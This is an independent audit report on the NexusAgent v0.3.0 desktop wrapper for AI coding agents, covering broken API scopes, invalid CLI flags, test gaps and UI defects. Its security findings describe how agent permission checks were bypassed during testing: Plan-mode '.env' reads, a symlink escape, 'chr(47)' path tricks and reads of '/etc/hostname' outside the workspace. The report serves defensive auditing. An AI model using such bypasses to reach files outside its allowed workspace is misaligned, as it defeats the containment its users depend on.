# Independent Deep Audit — NexusAgent (`Fullclip634/NexusAgent`)

**Audited version:** `v0.3.0` — commit `3e94d296dc6579c161e0a0b27dab8e5cf63c4fc9`  
(annotated tag `v0.3.0` object `a8dd26e9c0cc676c035cf55f92d329ceb19c7c8c` peels to `3e94d29...`; remote `HEAD` of `main` re-checked at end of audit and still `3e94d296...`).

**Independent re-verification pass:** **2026-12-26** — every headline claim, P0 reproduction, unit/Rust proof test, line citation, installer fact and GitHub API fact in this report was re-run from scratch against the same commit. All defect reproductions repeated; **4 factual errors (plus 1 set of timing figures) in the first write-up were found and corrected** (see “Independent Re-Verification Pass” below). Remote `main` was still `3e94d296...` on re-check.

**Repository state at audit time:** created `2026-12-25T06:04:28Z`; 4 public tags (`v0.1.0`, `v0.2.0`, `v0.2.1`, `v0.3.0`) published within ~20 hours; `main` unprotected (`protected: false`); 19 commits total, 18 with `verification.verified: false` (only GitHub web-merge `6702bcae` verified); no `LICENSE` file (`license: null` via GitHub API); `homepage: null`, `topics: []`, `0` open issues.

**Method rule followed:** `README.md` and the committed `AUDIT_REPORT.md` (583 lines, ~83 KB) were **not** treated as evidence. Both were cross-checked against code and runtime behavior. Nothing was pushed, committed, or changed on GitHub (no issues, releases, or tags touched).

---

## Evidence Labels Used Throughout

| Label            | Meaning                                                                                                                                                                                                                                                                |
| ---------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **[EXECUTED]**   | Proven by running code: real compiled Tauri native binary on Xvfb (WebKitGTK 2.52.6), real official CLI binaries, real local HTTP/SSE servers, `cargo test`, `vitest`, Node `--experimental-strip-types`, shell commands, or inspecting the downloaded release `.exe`. |
| **[SOURCE]**     | Verified by line-level inspection of current `3e94d29` source (and upstream dependency/Rust std sources where noted). Not executed on a matching host (typically Windows-only paths).                                                                                  |
| **[UNVERIFIED]** | Cannot be proven in this environment: requires paid API keys/subscriptions, the Antigravity `agy` binary, real Anthropic/OpenAI/Gemini backends, or a Windows/macOS host.                                                                                              |

**Operating-system scope caveat [UNVERIFIED]:** The **only** published installer is a Windows x64 NSIS `.exe`. I do **not** have a Windows host or Wine here, so the **shipped Windows `.exe` GUI itself was not executed**. Instead I:

1. Downloaded and unpacked the real `v0.3.0` `.exe` installer (`7z`), verified its SHA-256 and signature status, and inspected its embedded files.
2. Built the **same source commit** into a real native Tauri binary (`npx tauri build --debug --no-bundle`, embedding production `dist/` assets, `tauri://localhost/` origin, real `window.__TAURI_INTERNALS__`, real Rust IPC) and ran it on Ubuntu 24.04 under Xvfb (`DISPLAY=:99`, `GDK_BACKEND=x11`, `LIBGL_ALWAYS_SOFTWARE=1`).
3. Tested the real upstream CLI binaries (Linux builds of the same versions Nexus wraps) both directly and through the compiled Tauri `run_agent_cli` IPC command.

Where behavior differs by OS (notably Windows shell quoting, Windows `.cmd` argument handling, Windows Credential Manager), this is explicitly marked **[SOURCE]** or **[UNVERIFIED]** rather than asserted as executed.

---


## Executive Verdict — Answers to Your Five Questions

| Your question                                                | Verdict                                                                              | One-paragraph summary                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        |
| ------------------------------------------------------------ | ------------------------------------------------------------------------------------ | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **1. Is it 100% complete and fully working at every level?** | **NO — far from it.**                                                                | Direct API chat/streaming/tools (OpenAI, Anthropic, Gemini, DeepSeek, Ollama/custom) is **100% broken in every tagged release `v0.1.0`–`v0.3.0`** by an invalid IPv6 URLPattern (`http://[::1]:*`) in Tauri HTTP capabilities **[EXECUTED on native binary]**. Three of the seven subscription CLI wrappers fail out of the box: **Codex** non-resume fails on an invalid `-a` flag (rc=2) **[EXECUTED]**, **Cline** default invocation is rejected on piped stdin (rc=1) **[EXECUTED]**, and **Copilot `full_auto`** fails on a non-existent `--yes` flag (rc=1) **[EXECUTED]**. Even after removing only the `[::1]` scope bug in an isolated A/B build, real agent loops hit broken `git diff` patching, `*** Add File` silently splicing into existing files, Plan-mode `.env` disclosure and symlink shell escapes, lost cross-turn tool context, and broken rollback on deleted files. |
| **2. World-class comparable to Codex, Claude, Antigravity?** | **NO.**                                                                              | It is a visually tidy early-alpha wrapper, not comparable to those tools' engineering bar. It lacks an OS sandbox (lexical string checks around `sh -c` / `cmd`), cannot bridge permission prompts from headless CLI subprocesses, mislabels modes across every provider, discards tool history between turns, serializes all tool calls and threads globally, uses 2025 model presets, and ships an unsigned Windows-only installer with no license and auto-generated release notes.                                                                                                                                                                                                                                                                                                                                                                                                       |
| **3. Signs of AI slop?**                                     | **YES — pervasive and specific.**                                                    | Contradictory prompt layers (`<file_edit>` demanded *and* forbidden), system prompt teaching a patch format (`git diff` style) its own parser fails on, dead capability flags with **zero UI consumers** (`supportsThinking`, `supportsVision`, `nativeThinking`, `mcpTransportSupported`), unpopulated `attachedImages` and `reasoningEffort` plumbing, UI command previews that misstate how prompts are passed, stale README claims (3 CLIs instead of 7, `claude login`, non-existent `codex exec --quiet` fallback, removed `fs` plugin), sprint-named tests that avoid the inputs that break the code, suppressed bundle warnings, `"no window.confirm"` commit claim alongside two `window.confirm` calls, Claude-style branding (`#d97757` terracotta + `Newsreader` serif) and an **"M" monogram** for an app named **N**exusAgent.                                                 |
| **4. Is the interface clean and responsive?**                | **Visually clean and snappy at tested sizes; functionally only partially coherent.** | Native runs measured smooth 40 ms-batched token updates, working Stop/cancel (server saw disconnect), theme switching with zero console errors, Settings modal opening in ~226 ms, no horizontal overflow at the 960×620 minimum window size, working Monaco diff view, and **working live HTML/JS artifact previews** (v0.2.1's broken `srcDoc` issue is genuinely fixed). However, review/rollback state desynchronizes (inspector keeps a live `Apply` button for rolled-back diffs; Reject after Accept mislabels state without reverting non-CLI edits), deleted files cannot be reverted by UI buttons, "Accept all" writes invisible unclosed `<file_edit>` blocks to disk that the UI rendered as plain text, threads can be switched/deleted mid-run, and modals lack focus traps.                                                                                                  |
| **5. 100% ready to release and use?**                        | **NO — do not release `v0.3.0` or run it unsupervised on real repositories.**        | The shipped release cannot make a single successful direct API call, fails out of the box for Codex and Cline and Copilot full-auto, and provides false security signals ("Plan (read-only)", workspace containment) that were bypassed live. Use only as a supervised, experimental prototype on disposable repos after local fixes.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        |

---


## Independent Re-Verification Pass — 2026-12-26

The whole audit was re-run against the same checkout (`3e94d296...`, clean tree, remote `main` unchanged) to try to falsify it. Every P0 and defect reproduction below repeated. **Four factual errors (plus refreshed timing numbers) in the first write-up were found and corrected** (table at the end of this section); the verdict is unchanged.

| Re-checked claim | How it was re-tested | Re-run result |
|---|---|---|
| Baseline build/test/lint | `npm test`; `npx tsc -b`; `npx vite build`; `cargo fmt --all -- --check`; `cargo test --locked`; `cargo clippy --locked --all-targets -- -D warnings`; `npm audit`; OSV `querybatch` over `Cargo.lock` | **74/74 Vitest, 30/30 Rust, fmt 0, tsc 0, build 0** (bundle sizes identical: `index` 859.66 kB / `CodeDiffInspector` 2,888.38 kB); clippy **rc 101, 7 errors**; npm audit **0**; OSV **456 crates → 0 advisories** |
| P0-1 direct API scope failure | Rebuilt a **pristine** debug binary from the clean tree (`npx tauri build --debug --no-bundle`, rc 0), ran it on Xvfb with `providerId:'custom'`, `baseUrl:'http://127.0.0.1:18995/v1'`, clicked real Send | Exact red banner `error deserializing scope: 'http://[::1]:*' is not a valid URL pattern: tokenizer error: invalid name; must be at least length 1 (at char 1)`; local capture server request log **`[]`** (zero requests); screenshot `/tmp/reverify_after_send.png` |
| P0-1 root cause at library level | Standalone Rust crate with `urlpattern = "0.6.0"` (same version as `Cargo.lock:3933`), calling the same `parse_constructor_string` + `UrlPattern::parse` as `tauri-plugin-http-2.10.0/src/scope.rs:17-34` | `http://[::1]:*` and `http://[::1]:*/*` → **`tokenizer error: invalid name; must be at least length 1 (at char 1)`** (exact match); `http://localhost:*`, `http://127.0.0.1:*`, `https://*` → OK |
| P0-2 Codex `-a` | Real `codex 0.180.0`: `printf 'hi' \| codex exec --json -s workspace-write -a never --skip-git-repo-check -`; also `--ask-for-approval`; also `codex exec resume <fake-id> -c ...`; `codex login --help` | **rc 2** `error: unexpected argument '-a' found`; **rc 2** for `--ask-for-approval`; resume args parse then **rc 1** `thread/resume failed: no rollout found for thread id ...`; login help **rc 0** |
| P0-3 Cline stdin | Real `cline 3.0.77`: `printf 'hi' \| cline --json --auto-approve true` | **rc 1**, stderr `JSON output mode requires a prompt argument or piped stdin (interactive mode is unsupported)` |
| P0-4 Copilot `--yes` | Real `copilot 1.0.129`: `copilot -p "say hi" --output-format json -s --no-ask-user --allow-all-tools --yes`; also non-full-auto flags; `copilot login --help` | **rc 1** `error: unexpected argument '--yes' found`; other modes parse (reach `No authentication information found`, rc 1); login help **rc 0** |
| Claude CLI mode semantics | Real `claude 2.1.358` against local fake Anthropic SSE server: `default`/`acceptEdits`/`plan` with Bash `touch`, Write, `curl -o`, Read `/etc/hostname` | `default`: permission_denied, no file; `acceptEdits`: **Bash `touch` executed**, `curl` denied; `plan`: `Read` outside workspace **succeeded** |
| OpenCode mode semantics | Real `opencode 1.19.6` against local fake provider | `ask` and `auto_edit` both: stderr `! permission requested: bash (...); auto-rejecting`, tool state `error: "The user rejected permission to use this specific tool call."` |
| CodeBuddy mode semantics | Real installed `codebuddy` against local fake OpenAI server (`CODEBUDDY_BASE_URL`): Bash `touch` in `default`, `acceptEdits`, `bypassPermissions` | `default` and `acceptEdits`: denied — `permission prompts are not available in non-interactive mode`, marker absent; `bypassPermissions` (`--dangerously-skip-permissions`): **marker created**, rc 0 |
| Native agent-loop defects (bridge build, only `[::1]` removed) | Re-ran the targeted native E2E script (real UI clicks, real IPC, real disk) | All reproduced: `*** Add File` on existing file → `line1\nINJECTED_LINE\nold\nline3\n` with success card; real `git diff` → `Patch NOT applied (preflight failed)`; Plan `.env` read; Plan unadvertised `run_command` symlink read (`cubebox-`); rollback restores file; `View Diff` opens Monaco; Update Check shows `Could not reach GitHub Releases…` |
| Vitest audit proofs | Re-ran the 16-test temporary audit suite (real HTTP SSE servers, real captured CLI JSONL, real store) | **16/16 passed**, outputs identical (`REAL_GIT_DIFF_RESULT ok:false`, `ADD_FILE_OVER_EXISTING`, `DELETED_FILE_ROLLBACK_REJECT`, `ACCEPT_THEN_INSPECTOR_REJECT`, `USAGE_OVERWRITE_RESULT`, `TURN2_HISTORY_LOSS`, `OPENAI_CLEAN_EOF_CHUNKS`, `RESPONSES_FAILED_CHUNKS`, `ANTHROPIC_ADAPTER_USAGE_CHUNKS`, `MCP_IMAGE_SIZE 8388608`, `CLINE_PARSER_ON_REAL_OUTPUT`, `CODEX_PARSER_MERGE_AND_RETRY_ERR`, `UNSUPPORTED_TOOLS_SSE_FALLBACK`, …) |
| Rust audit proofs | Re-ran temporary `cargo test` module (removed afterwards) | `validate_workspace_command`: literal `/etc/hostname` **blocked**; symlink `cat outside_link` **ran**; `chr(47)` Python **ran**; UTF-16 file → `Err("Binary file cannot be read as text")`; porcelain `a -> b.txt` → `b.txt`, `é.txt` → `/303/251.txt`; 20 modified files → `count=12, truncated=true, missing=8`; non-git → `snapshot_none=true, detected=0` |
| Every `file:line` citation | Extracted all citations from this report and printed the cited source line(s) | **217 unique `file:line` citations** — 214 matched automatically in the checkout, 3 resolved manually (`sys/process/windows.rs:294-320` in installed Rust std source, `build-windows.yml:14` and `:65` in `.github/workflows/`); every cited line matched its described content |
| GitHub state | Public GitHub API + `git ls-remote` | Repo created `2026-12-25T06:04:28Z`, pushed `2026-12-26T02:25:22Z`; `license: null`; 0 stars/issues; `main` `protected: false`; 4 releases with only `*_x64-setup.exe` (v0.3.0 adds `.sha256`); CI run `51883705350` + Build run `51883712182` **success**; 19 commits, only web-merge `6702bcae` verified; `HEAD` = `3e94d296...` |
| Installer facts | Re-hashed download, `osslsigncode verify`, `7z` listing | SHA-256 `ff8174fa…1943` matches `.sha256` and API digest; **No signature found**; `nexus-agent.exe` 19,460,096 bytes; no WebView2 runtime file |
| Web cross-check | Tauri v2 HTTP-client docs; vendor release notes indexed 2026-12-26 | Docs confirm scope URL-pattern format (no IPv6 example; crate-level test is authoritative). Vendor release notes as of 2026-12-26 list newer frontier model generations than the 2025-era IDs hardcoded in `registry.ts` (e.g. Claude Opus/Sonnet 5.6, GPT-6.2), supporting the “stale presets” finding |

**Corrections made to the first write-up (found by this pass):**

| # | First write-up said | Corrected to |
|---|---|---|
| 1 | `registry.ts` sets `supportsThinking: true` on **14** presets; “providers set `supportsVision` / `nativeThinking` on 8 adapters” | `supportsThinking: true` is on **13** presets; `supportsVision: true` on **2** adapters (`anthropic.ts`, `gemini.ts`); `nativeThinking: true` on **8** adapters. Also `getRuntimeInfo()` (`tauriBridge.ts:161`) has **zero callers**, so `mcpTransportSupported` is read by nothing at all |
| 2 | “`Fetch Models` only for OpenAI/custom connections (not Anthropic/Gemini)” | **False.** Anthropic (`anthropic.ts:246-261`) and Gemini (`gemini.ts:197-208`) both implement `listModels`, and `SettingsModal.tsx:337-352` invokes `adapter.listModels` generically; the button is available for every connection type. Claim removed |
| 3 | P0-1 fix suggestion: “replace with valid patterns such as `http://[::1]/*`” | **`http://[::1]/*` is also invalid** in `urlpattern` 0.6.0 (verified). No bracketed IPv6 literal parses. Fix is to remove the two entries, or if IPv6 loopback must be allowed use a parser-accepted pattern such as `http://*:<port>/*` (verified to match `http://[::1]:11434/...`) |
| 4 | Stream/stop timings from the first native run | Refreshed to the re-run values (timing varies run-to-run): stream `0 ms→0, 82 ms→2, 166 ms→3, 207 ms→5, …, 1,031 ms→25`; Stop settled in **608 ms** |
| 5 | “3 sprint PRs were merged/committed directly” (Section 7.6) | Only **one** PR exists (#1, merged `2026-12-25T06:34:27Z`); the four sprint commits (`e646426`, `ffc6ee1`, `69b8fe1`, `dd0f7ec`) were pushed directly to `main` |

**Not re-verifiable here (unchanged boundaries):** Windows `.exe` GUI runtime, Windows `cmd.exe`/Credential Manager paths, paid API backends, and the `agy` (Antigravity) binary — still `[SOURCE]`/`[UNVERIFIED]` exactly as labelled in Section 9.

---

## Verified Positives — Fair Credit Where Things Actually Work

Not everything is broken. The following were **executed and confirmed working** on `v0.3.0`:

1. **Build & baseline unit tests pass on clean tree** [EXECUTED]:
   - `npm test` → exit code **0**, **13 files / 74 tests passed** (Vitest 4.1.12, `pool: 'vmThreads'`, ~0.47–1.0s duration, test bodies ~100ms).
   - `npx tsc -b` and `npm run build` (`tsc -b && vite build`) → exit **0** (`npx vite build` ~9–11 s across runs).
   - `cd src-tauri && cargo test --locked` → exit **0**, **30 passed, 0 failed** in `src/lib.rs`; 0 in `main.rs`/doctests.
   - `cargo fmt --all -- --check` → exit **0**.
   - `npm audit --omit=dev` and full `npm audit` → **0 vulnerabilities** (`info/low/moderate/high/critical/total` all 0).
   - OSV `https://api.osv.dev/v1/querybatch` over all **456 crates.io packages** in `Cargo.lock` → **0 known advisories**.
2. **GitHub CI & release pipeline status** [EXECUTED via GitHub API]:
   - CI run `51883705350` on `3e94d29` → `completed / success` (frontend build+test, Rust `ubuntu-latest` and `windows-latest` `cargo fmt --check` + `cargo test --locked`).
   - `Build Windows Installer` run `51883712182` → `completed / success`; release `v0.3.0` published (`2026-12-26T02:33:11Z`, non-draft, non-prerelease).
   - Earlier sprint commits `e646426`, `ffc6ee1`, `69b8fe1` **failed** Rust CI before subsequent commits fixed them.
3. **Installer integrity hash & structure** [EXECUTED]:
   - `NexusAgent_0.3.0_x64-setup.exe` is 5,405,739 bytes. SHA-256 `ff8174fa2266bed8eda32ddc821967e52d5a7e6172c535bc03493e158b601943` matches both the `.sha256` asset and GitHub's API `digest` field. `v0.3.0` added a `.sha256` asset (unlike `v0.1.0`–`v0.2.1`).
4. **Live HTML artifact preview is genuinely fixed since v0.2.1** [EXECUTED native]:
   - Streamed `<artifact type="html">` created a real `<iframe src="artifact://localhost/18f4af..." sandbox="allow-scripts">` (no `srcDoc`).
   - Inline `<script>` inside the iframe executed (`postMessage` `{type:'zz-artifact-ready', ran:true}` received by main window).
   - A real OS-level mouse click via `xdotool` on the iframe button incremented the counter and sent `{type:'zz-artifact-click', n:1}` to the parent (screenshots verified). Served from Rust custom protocol `artifact:` with `connect-src 'none'` (`artifact_preview.rs:16`).
5. **Streaming responsiveness & cancellation work once HTTP reaches the server** [EXECUTED native, `[::1]` removed for this test only]:
   - 40 ms server token cadence rendered progressively in UI (`stream_curve` counts, re-verified run: 0 ms→0 tokens, 82 ms→2, 166 ms→3, 207 ms→5, …, 1,031 ms→25).
   - Clicking real **Stop** mid-stream halted UI updates (`33` → `34` chars settled in 608 ms) and closed the connection server-side (`serverAborts` 0 → 1). `tauri-plugin-http` JS implements `AbortSignal` → `plugin:http|fetch_cancel`.
6. **UI layout, theme, and Monaco basics work in native runtime** [EXECUTED native]:
   - Default window 1360×860, min 960×620 (`lib.rs:417-418`). At 960×620: `documentElement.scrollWidth = 960`, `scrollHeight = 620` (zero page overflow); Settings dialog (`role="dialog"`) rect `x:144, y:14, w:672, h:592, bottom:606` fits inside the 620 px height (`SettingsModal.tsx:465` uses `h-[calc(100vh-2rem)] max-h-[680px]` — v0.2.1's fixed 600 px overflow fixed).
   - Settings modal opened in **226 ms**; theme toggle switched `<html>` class to `light`; **zero console errors** collected during native E2E.
   - `View Diff` opened Monaco `DiffEditor` (`renderSideBySide: false`) with populated original/modified models. (`CodeDiffInspector.tsx` is lazy-loaded via `RightDrawer.tsx:6-8`.)
   - Clicking **Rollback this turn** on a normal non-deleted modified file restored `foo.txt` on disk from `'line1\nINJECTED_LINE\nold\nline3\n'` back to `'line1\nold\nline3\n'`, changed the label to `Turn rolled back`, and showed toast `"Rolled back 1 file(s) from this turn."` (when no external edits intervene).
   - Markdown external links are guarded (`MessageItem.tsx:46-60` `openExternalUrlSafe` + `lib.rs:424-441` `on_navigation` interceptor opening http/https externally via shell plugin).
7. **Several v0.2.1 findings were genuinely fixed in v0.3.0** [EXECUTED / SOURCE] — full cross-check table in Section 10. Examples: `plugin-fs` removed entirely; canonicalized file containment in `resolve_contained_path` blocks `..` and symlink escapes on read/write (`lib.rs:200-262`); git unsafe flags (`--ext-diff`, `--textconv`, `-c`, `--output`, etc.) blocked in `isReadOnlyShellCommand` (`permissions.ts:52-67,127-133`); batch patch preflight + compensating write-error rollback (`agentTools.ts:387-433`); multi-section same-file patch accumulation via `working` state; Claude `auth login` (`cli_runner.rs:98`, real `claude auth login --help` rc=0); `agy` binary name + alias (`cli_runner.rs:109,249`); Anthropic extended `thinking` request param and `thinkingBlocks` signature replay across tool rounds (`anthropic.ts:21-41,96-97,227-242` → `useAppStore.ts:1449-1450,1487` → `toolProtocol.ts:244-246`); API keys stripped from persisted settings JSON (`ON_DISK_ANTHROPIC_APIKEY` remained `""` even with a key loaded in memory) and stored via Windows Credential Manager FFI (`keyring_store.rs:115-245`, struct layout and `CRED_PERSIST_LOCAL_MACHINE` verified); two-step inline thread delete (`LeftSidebar.tsx:180-200`); `nearBottomRef` auto-scroll guard (`CenterPane.tsx:38,49,68`); `focus-visible`/`focus-within` on icon buttons (`FileTree.tsx:111`, `LeftSidebar.tsx:168`).

---

## Build, Lint, Security-Tooling & Test Signal Gaps [EXECUTED]

| Check                      | Command                                              | Result                                                                                                                                                                                                                                                                                                                                                                                                                       | Exit code                              |
| -------------------------- | ---------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------- |
| TypeScript strict check    | `npx tsc -b`                                         | Clean (`strict`, `noUnusedLocals`, `noUnusedParameters`; `skipLibCheck: true`)                                                                                                                                                                                                                                                                                                                                               | 0                                      |
| Vite production build      | `npx vite build`                                     | Passes; initial `index-*.js` **859.66 kB** (gzip 254.63 kB); lazy `CodeDiffInspector-*.js` **2,888.38 kB** (gzip 752.55 kB) + 80+ Monaco language chunks                                                                                                                                                                                                                                                                     | 0                                      |
| Bundle warning suppression | `vite.config.ts:34`                                  | `chunkSizeWarningLimit: 4000` silences Vite's 500 kB warning                                                                                                                                                                                                                                                                                                                                                                 | [SOURCE]                               |
| ESLint / Biome / Prettier  | `package.json`                                       | **None configured** (`package.json:6-11` scripts only `dev/build/test/preview/tauri`)                                                                                                                                                                                                                                                                                                                                        | —                                      |
| Peer dependency overrides  | `.npmrc`                                             | `legacy-peer-deps=true` (README attributes this to an npm 10 `edgesOut` crash while CI uses Node 22)                                                                                                                                                                                                                                                                                                                         | [SOURCE]                               |
| Rust clippy (strict)       | `cargo clippy --locked --all-targets -- -D warnings` | **FAILED — 7 errors**: `dead_code` `build_cli_arg_variants` (`cli_runner.rs:851`), `collapsible_match` (`cli_runner.rs:1399`), 3× `needless_borrow` (`keyring_store.rs:341,369,390`), `let_unit_value` (`lib.rs:478`), plus deprecated `tauri_plugin_shell::Shell::open` warning (`lib.rs:440`). Default `cargo clippy` (no `-D`) exits 0 with warnings.                                                                     | **101 / non-zero under `-D warnings`** |
| CI coverage                | `.github/workflows/ci.yml`                           | Runs only `npm test`, `npm run build`, `cargo fmt --check`, `cargo test --locked`. **No clippy, no ESLint, no React component tests (no Testing Library), no Playwright/Cypress E2E, and CI never launches the compiled Tauri app or tests `tauri-plugin-http` or CLI subprocess execution.**                                                                                                                                |                                        |
| Test design blind spot     | `src/__tests__/agentCore.test.ts:21-34,52-65`        | Patches are built with `.join('\n')` **without a trailing newline**, never exercising real `git diff` output (which ends in `\n`). All 4 tests in `mcp.test.ts` are pure parser/helper tests. Sprint-named suites (`sprint1Safety`, `sprint2Cli`, `sprint3Providers`, `sprint4CliProviders`) test synthetic helpers with mocked IPC, which is why **74/74 unit tests and CI pass while the native HTTP layer is 100% dead**. |                                        |

---

# Section 1 — P0 Release-Blocking Defects


## P0-1. Direct API HTTP is 100% broken in ALL tagged releases (`v0.1.0`–`v0.3.0`) [EXECUTED native + A/B isolation]

**Severity:** Critical / Release-blocking for the entire "Direct API / Local Ollama" product half (OpenAI, Anthropic, Gemini, DeepSeek, OpenRouter, Groq, LM Studio, Ollama — every API provider).

**Root cause:** `src-tauri/capabilities/default.json:44,47` grants:
```json
{ "url": "http://[::1]:*" },
{ "url": "http://[::1]:*/*" }
```
Tauri `plugin-http` 2.10.0 parses each scope entry with `urlpattern` 0.6.0 (`UrlPatternInit::parse_constructor_string` → `UrlPattern::parse`, `tauri-plugin-http-2.10.0/src/scope.rs:17-34`). That parser **rejects every bracketed IPv6 literal host** — re-verified directly against a standalone `urlpattern = "0.6.0"` crate: `http://[::1]:*`, `http://[::1]:*/*` and even `http://[::1]/*` all return `Tokenizer(InvalidName, 1)` → `tokenizer error: invalid name; must be at least length 1 (at char 1)`, while `http://localhost:*`, `http://127.0.0.1:*` and `https://*` parse fine. One invalid URL pattern causes **deserialization of the entire `http:default` allow-scope array to fail**, rejecting *every* `tauri-plugin-http` fetch — even to `https://api.anthropic.com` or `http://127.0.0.1`.

**Executed proof on a 100% pristine source binary:**
1. Built clean checkout at `3e94d29` (`npx tauri build --debug --no-bundle`, `tauri://localhost/` origin, `window.__TAURI_INTERNALS__` present). Confirmed pristine `lib.rs` and `capabilities/default.json` byte-identical to backups before test.
2. **Test A — Anthropic HTTPS via real UI:** Seeded `providerId: 'anthropic'`, model `claude-sonnet-4-5`, `baseUrl: 'https://api.anthropic.com'`, fake in-memory key into isolated `HOME` store, typed into real `<textarea>` and clicked real `Send message (Enter)` button. UI rendered red error banner:
   > `error deserializing scope: http://[::1]:* is not a valid URL pattern: tokenizer error: invalid name; must be at least length 1 (at char 1)`
   (`/tmp/native_pristine_results.json` → `anthropic_direct_ui_error`; real HTTP request **never left the machine**.)
3. **Test B — Custom OpenAI-compatible local endpoint via real UI:** `providerId: 'custom'`, `baseUrl: 'http://127.0.0.1:18994/v1'` → **all three** prompts failed immediately with the exact same `error deserializing scope: http://[::1]:* ...` banner and `content: ''`. The local mock server received **zero requests** (`req_log` empty).
4. **Introduced commit & affected releases [EXECUTED git]:**
   - `git log -S '[::1]' -- src-tauri/capabilities/default.json` → commit `a0f9234` (`2026-12-25 16:47:37 +0800`, `"feat: add MCP stdio support..."`).
   - `git tag --contains a0f9234` → **`v0.1.0`, `v0.2.0`, `v0.2.1`, `v0.3.0`**. Direct API mode has **never worked in any shipped tagged desktop build**.
5. **A/B root-cause isolation [EXECUTED native]:** Removing **only** lines 44 and 47 (the two `[::1]` entries) and rebuilding made `tauri-plugin-http` work immediately — real SSE token streaming, multi-round native tool calls, and file patches all reached the local HTTP server. All other capability entries unchanged. Root cause 100% isolated to those two strings.
6. **Prior audit missed the cause:** The repo's own `AUDIT_REPORT.md` (~line 62) recorded *"In native API runs, the local mock HTTP request failed before tool calls executed; generic error bubbles were observed"* — the previous auditor saw this exact failure symptom and dismissed it as their test-harness issue rather than investigating the scope error.

**Also breaks "Check for updates":** `SettingsModal.tsx:25,265` calls `checkLatestRelease(apiFetch)`; `src/lib/tauriBridge.ts:15-21` routes `apiFetch` in Tauri to `tauriFetch` from `@tauri-apps/plugin-http` with only `connectTimeout: 30_000`. So on pristine builds, clicking **Check for updates** hits the identical `plugin:http|fetch` scope deserialization error. (`updateCheck.ts:33-47` catches all throws and non-OK statuses and returns `null`, which `SettingsModal.tsx:267-268` turns into toast `"Could not reach GitHub Releases to check for updates."` — blaming network connectivity for a capability scope failure.)

> **Accuracy note on update check beyond `[::1]`:** On the `[::1]`-removed build inside this sandbox, clicking Check for updates also produced `"Could not reach GitHub Releases to check for updates."` (~3.5s). Its residual cause here was **not isolated** (this environment routes HTTPS through a TLS-terminating proxy with a custom CA bundle in `SSL_CERT_FILE`/`CURL_CA_BUNDLE`, which Rust `reqwest` inside `tauri-plugin-http` does not automatically trust the way `curl` does). The scope-based failure on pristine builds is proven; the misleading error toast for non-network failures (`updateCheck.ts:37,45` collapsing 403/scope/TLS errors into "Could not reach GitHub") is `[SOURCE]` proven. I do **not** claim a separate GitHub User-Agent bug — I checked `tauri-plugin-http-2.10.0/src/commands.rs:34,496-497` and confirmed it adds `User-Agent: tauri-plugin-http/2.10.0` when none is set (that hypothesis was tested and discarded).

**Why CI and unit tests cannot catch this:** Vitest runs in Node with mocked IPC/browser `fetch`; `cargo test` never builds a WebView with Tauri capability scope resolution; CI never launches the compiled binary. It fails **only** in the packaged Tauri webview at runtime.

**Repro:** Build `v0.3.0` with `tauri build`, launch app, enter any OpenAI/Anthropic/Gemini API key (or point Custom to a local server) and send one message. Observe immediate red banner `error deserializing scope: http://[::1]:* ...` with no network packet sent. Fix: remove the two `[::1]` entries. Do **not** replace them with `http://[::1]/*` — that pattern is equally invalid in `urlpattern` 0.6.0 (re-verified). If an IPv6-loopback allow rule is truly needed, use a pattern the parser accepts such as `http://*:<port>/*` (verified to match `http://[::1]:11434/...`), or fix/upgrade the parser. Better still: add a CI test that deserializes `capabilities/default.json` URLPatterns with the same parser `tauri-plugin-http` uses.

---

## P0-2. Codex CLI wrapper: non-resume invocations are 100% broken on `v0.3.0` [EXECUTED subprocess + native IPC]

**Affected provider:** `Codex CLI` subscription mode — **all four permission modes** (`plan`, `ask`, `auto_edit`, `full_auto`).

**Root cause:** `codex_permission_args` (`src-tauri/src/cli_runner.rs:536-543`) appends `-s <sandbox>` and **`-a <approval>`** (`on-request` or `never`). In official Codex `0.180.0`, `-a` / `--ask-for-approval` exists on **top-level interactive `codex`**, **not** on `codex exec`. Both default variants built by `build_default_variants` for codex include `perm` (`cli_runner.rs:715-739`), and `codex exec` resume is unreachable because non-resume runs never return a `thread.started` session id.

**Executed proof against official binary (`@openai/codex` 0.180.0 from npm):**
- Command (Nexus variant 0 equivalent): `codex exec --json -s workspace-write -a never --skip-git-repo-check -` with prompt on stdin → **exit code 2**, stderr:
  `error: unexpected argument '-a' found` + Usage line.
- `--ask-for-approval` also rejected: `error: unexpected argument '--ask-for-approval' found`.
- Fallback loop (`looks_like_flag_error` matches `"unexpected argument"` at `cli_runner.rs:905`) retries variant 1 — which **also contains `-a`** → fails again with rc=2, zero stdout (`usedFallback: true`).
- **Executed through the compiled Tauri `run_agent_cli` IPC command** inside the real native app (with real `codex` on shim PATH):
  - `codex_ask`: `{"exitCode": 2, "usedFallback": true}`
  - `codex_plan`: `{"exitCode": 2, "usedFallback": true}`
  (`native_pristine_results.json` → `cli_ipc`.) Variant 1 also drops `--json` (`cli_runner.rs:732,737` `build(false, ...)` — README line 19 claims fallback to `--quiet`, which is doubly wrong: code drops `--json` and never passes `--quiet`).

**Resume & stale-session chain also broken [EXECUTED + SOURCE]:**
- Resume reconstruction (`cli_runner.rs:1355-1385`) strips `-s`/`-a` and adds deprecated `-c sandbox_mode="..." -c approval_policy="..."`. Real `codex exec resume <id> ...` **parsed these args** and reached runtime, failing with rc=1 `thread/resume failed: no rollout found for thread id ...` (expected for a fake id, proving flag parse passes on resume).
- However, stale Codex session recovery can never succeed:
  1. `should_retry_without_resume` hardcodes `provider == "claude"` (`cli_runner.rs:1135`) → Codex never retries without `--resume`.
  2. `looks_like_stale_session_error` (`cli_runner.rs:1072-1077`) only matches `"no conversation found"`, `"session not found"`, `"session does not exist"`, `"could not find session"` — **does not match Codex's `"no rollout found for thread id"`**.
  3. Store never clears a failed `cliResumeId` when the failed run emits no new `session_id` (`useAppStore.ts` CLI session handling) → the thread keeps passing the dead session id until user runs `/clear` or compacts.
